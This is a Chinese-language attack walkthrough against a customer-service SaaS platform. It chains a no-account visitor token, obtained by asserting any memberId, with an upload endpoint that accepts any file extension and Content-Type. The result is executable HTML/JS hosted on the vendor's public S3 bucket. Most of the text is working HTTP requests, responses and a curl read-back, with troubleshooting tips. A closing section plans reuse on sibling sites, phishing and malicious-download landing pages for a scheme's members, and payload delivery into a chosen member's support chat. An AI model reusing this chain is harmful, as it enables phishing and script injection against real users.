# SmartChat 客服 SaaS：访客素材上传 → 任意扩展名 → 公开 S3 桶（可执行 HTML 托管）

## 0. 指纹与入口定位（判型）

- 客服前端域名形如 `cs.<vendor-domain>`，客服页地址形如
  `https://cs.<vendor-domain>/PLUGIN_<yyyymmddHHMMSS>_<10hex>?metadata={"memberId":"$CustomerAccount"}`
  → 其中 `PLUGIN_xxx` 就是后面 register 要用的 **pluginCode**（公开值，不是凭据）。
- 后端为 ASP.NET Core，接口族：
  - 访客身份：`/api/plugins/visitor/{captcha,register,messages}`
  - 素材上传：`/api/plugins/visitor/upload/policy`（策略）、`/api/materials/uploads/*`（真正落盘）
- 先确认 captcha 关着（这一段决定"零成本"是否成立）：
  ```http
  GET /api/plugins/visitor/captcha?pluginCode=PLUGIN_<yyyymmddHHMMSS>_<10hex>
  -->
  200 {"code":200,"data":{"enabled":false}}
  ```
  `enabled:true` 时需先过人机验证，本链路的"零成本"前提不成立（但仍可试 register 是否真的校验）。

## 1. 用任意 memberId 换 visitor JWT（无需账号）

```http
POST /api/plugins/visitor/register
Content-Type: application/json

{"pluginCode":"PLUGIN_<yyyymmddHHMMSS>_<10hex>","memberId":"<任意数字，如 999999999>","requestRecoveryCredential":true}
-->
200 {"code":200,"data":{"token":"eyJhbGciOiJIUzI1NiIs..."}}
```
后续所有请求带 `Authorization: Bearer <token>`。

> 注意：这里 `memberId` 被服务端当作已认证身份断言，属于另一条独立缺陷
> （冒用他人客服会话）。本条只把它当作"免费拿一个上传身份"的垫脚石。

## 2. 读上传策略，拿真实上传基路径

```http
GET /api/plugins/visitor/upload/policy
Authorization: Bearer <token>
-->
200 {"preferDirectMaterialUpload":true,
     "materialUploadBasePath":"/api/materials",
     "maxGenericFileBytes":52428800,
     "chunkSizeBytes":5242880}
```
判据：`materialUploadBasePath` 给出之后 init 的路径前缀；`maxGenericFileBytes` 是单文件上限（50MB 级）。

## 3. init：声明任意扩展名 + 任意 Content-Type

```http
POST /api/materials/uploads/init
Authorization: Bearer <token>
Content-Type: application/json

{"fileName":"probe.html","contentType":"text/html","fileType":"file",
 "fileSize":72,"chunkSize":5242880,"clientUploadKey":"x"}
-->
200 {"code":200,"data":{"uploadId":"356f36a7a6af46f0a0294e235d429b02"}}
```
关键点：
- `fileType` 用 `file`（"泛文件"分支）——服务端对这一分支**没有扩展名白名单**。
- `contentType` 就是最终落到 S3 的 `Content-Type`，**客户端说了算**。
- `fileSize` **必须等于文件实际字节数**，否则后续 chunk/complete 报错。
- 期望观察：`.html` / `.aspx` / 任意后缀都返回 200 + uploadId。

## 4. 分片上传 chunk/0

```http
POST /api/materials/uploads/356f36a7a6af46f0a0294e235d429b02/chunks/0
Authorization: Bearer <token>
Content-Type: multipart/form-data; boundary=----Y..

------Y..
Content-Disposition: form-data; name="file"; filename="probe.html"
Content-Type: text/html

<html><body><script>alert(document.domain)</script>SCPROBE</body></html>
------Y..--
-->
200 {"code":200,"data":{"uploadedChunks":[0],"uploadedBytes":72}}
```
> 若 `uploadedBytes` 与 `fileSize` 不等，说明 init 里的 fileSize 填错了，重新 init。

## 5. complete：拿 fileUrl

```http
POST /api/materials/uploads/356f36a7a6af46f0a0294e235d429b02/complete
Authorization: Bearer <token>
Content-Type: application/json

{}
-->
200 {"code":200,"data":{"fileUrl":"https://amzn-s3-livechatoss.s3.ap-east-1.amazonaws.com/tenant/<tenantId>/materials/2026/11/13/6a5016a4d2584e7f87f781d7a119ab8a.html"}}
```
键名结构：`tenant/<tenantId>/materials/<yyyy>/<mm>/<dd>/<32hex><原扩展名>`
—— 目录不可控（服务端取 basename 归一，`./../evil.aspx` → `evil.aspx`），但**扩展名原样保留**。

## 6. 匿名回读（判据所在）

```bash
curl -sS -D - --noproxy '*' \
  'https://amzn-s3-livechatoss.s3.ap-east-1.amazonaws.com/tenant/<tenantId>/materials/2026/11/13/6a5016a4d2584e7f87f781d7a119ab8a.html'
```
期望：
```
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 72

<html><body><script>alert(document.domain)</script>SCPROBE</body></html>
```
- **完全不带** Authorization / Cookie / 签名参数。
- `Content-Type` 与 init 时提交的一致 → 浏览器打开即执行 JS。

同法用 `fileName=t1.aspx` 复测：fileKey `tenant/<tenantId>/materials/<date>/e7854473d9f94f9f8023d7e6d83e6d1f.aspx`，
匿名 GET 200、63 字节原样返回（S3 不解析 .aspx，仅作为对象托管）。

## 7. 能力边界（已实测证否的升级路线）

| 尝试 | 结果 | 结论 |
|---|---|---|
| `GET https://<bucket>.s3.<region>.amazonaws.com/?list-type=2`（列桶） | 403 AccessDenied | 无 ListBucket，不能枚举他人素材 |
| 匿名 `PUT <object>` / `PUT ?acl` | 403 AccessDenied | 桶不可写、ACL 不可改 |
| `http://<bucket>.s3-website.<region>.amazonaws.com/...` | NoSuchWebsiteConfiguration | 无 static website 托管，不存在"桶即站点"执行面 |
| 上传 .aspx 期待解析 | 200 但原样返回 | 纯对象存储，**不是 webshell / 不是 RCE** |

因此本条的定性是：**厂商 S3 域上的任意 HTML/JS 托管**（钓鱼页、载荷分发、伪装官方素材域、
配合客服话术投递的"官方链接"）。别在报告里写成 getshell。

## 8. 常见失败排查

1. **回读是代理页/假 200** → 本机有系统代理，必须 `--noproxy '*'` 或 urllib `ProxyHandler({})`。
2. **init 失败 400** → `fileSize` 与实际字节数不一致，或 `chunkSize` 超过策略值。
3. **chunks 返回空 uploadedChunks** → uploadId 过期（重新 init）或 chunk 序号不连续。
4. **complete 返回无 fileUrl** → 有 chunk 没传完 / 分片数不匹配。
5. **回读 Content-Type 是 octet-stream** → 该实例忽略客户端 contentType（版本差异），此时仍可托管 HTML
   但浏览器不会直接渲染，价值下降，应在结论里区分。
6. **register 401/带 captcha** → 该租户开了人机验证，先按第 0 步确认 `enabled`。

## 9. 情报价值

- 同族客服 SaaS 站点可直接复用第 1–6 步（路径族固定，只有 `cs.<domain>` 与 pluginCode 变化）。
- 上传成功即获得"厂商自有域名 + 匿名可读 + 可控 Content-Type"的托管点，可作为对**同一批资金盘会员**的
  钓鱼/诱导下载落点，可信度远高于自建域名。
- 与 `/api/plugins/visitor/register` 的身份断言缺陷叠加，还能把 payload 精确投递给指定会员的客服会话。